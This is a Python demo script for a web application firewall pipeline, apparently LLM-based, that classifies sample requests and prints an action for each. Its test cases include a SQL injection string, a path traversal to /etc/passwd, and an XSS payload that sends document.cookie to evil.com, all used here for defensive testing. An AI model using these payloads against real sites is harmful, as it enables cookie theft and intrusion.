"""
Demo script: run the pipeline against a set of example requests and print
the decision for each.

Usage:
    python examples/demo.py
"""

import sys
import os

# Allow running from repo root
sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from main import Pipeline, load_config
from src.detector.anomaly import RequestFeatures

# Example traffic scenarios
EXAMPLES = [
    {
        "desc": "Normal product search",
        "uri": "/api/products",
        "method": "GET",
        "params": {"q": "laptop", "page": "1"},
        "ip": "203.0.113.10",
        "ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
    },
    {
        "desc": "SQL injection attempt",
        "uri": "/api/user",
        "method": "GET",
        "params": {"id": "1' OR '1'='1--"},
        "ip": "198.51.100.5",
        "ua": "sqlmap/1.7",
    },
    {
        "desc": "XSS payload",
        "uri": "/api/comment",
        "method": "POST",
        "params": {"body": '<script>document.location="http://evil.com/steal?c="+document.cookie</script>'},
        "ip": "198.51.100.9",
        "ua": "Mozilla/5.0",
    },
    {
        "desc": "Path traversal",
        "uri": "/api/files",
        "method": "GET",
        "params": {"path": "../../etc/passwd"},
        "ip": "198.51.100.3",
        "ua": "curl/7.68.0",
    },
    {
        "desc": "Internal health check (whitelisted IP)",
        "uri": "/health",
        "method": "GET",
        "params": {},
        "ip": "10.0.0.1",
        "ua": "kube-probe/1.28",
    },
    {
        "desc": "Googlebot crawl (whitelisted UA)",
        "uri": "/api/products",
        "method": "GET",
        "params": {"q": "laptop"},
        "ip": "66.249.66.1",
        "ua": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    },
]


def run_demo():
    cfg = load_config()
    pipeline = Pipeline(cfg)

    # Pre-populate baseline with clean traffic
    clean = RequestFeatures(
        uri="/api/products", method="GET",
        params={"q": "phone", "page": "1"},
        client_ip="1.2.3.4",
    )
    for _ in range(200):
        pipeline.train_baseline(clean)

    print("=" * 70)
    print(" LLM-WAF Pipeline Demo")
    print("=" * 70)

    for ex in EXAMPLES:
        req = RequestFeatures(
            uri=ex["uri"],
            method=ex["method"],
            params=ex["params"],
            client_ip=ex["ip"],
            user_agent=ex["ua"],
        )
        result = pipeline.process(req)
        print(f"\nScenario : {ex['desc']}")
        print(f"  IP     : {ex['ip']}")
        print(f"  URI    : {ex['uri']}")
        print(f"  Params : {ex['params']}")
        print(f"  Action : {result.action.value.upper()}")
        print(f"  Reason : {result.reason}")

    print("\n" + "=" * 70)


if __name__ == "__main__":
    run_demo()
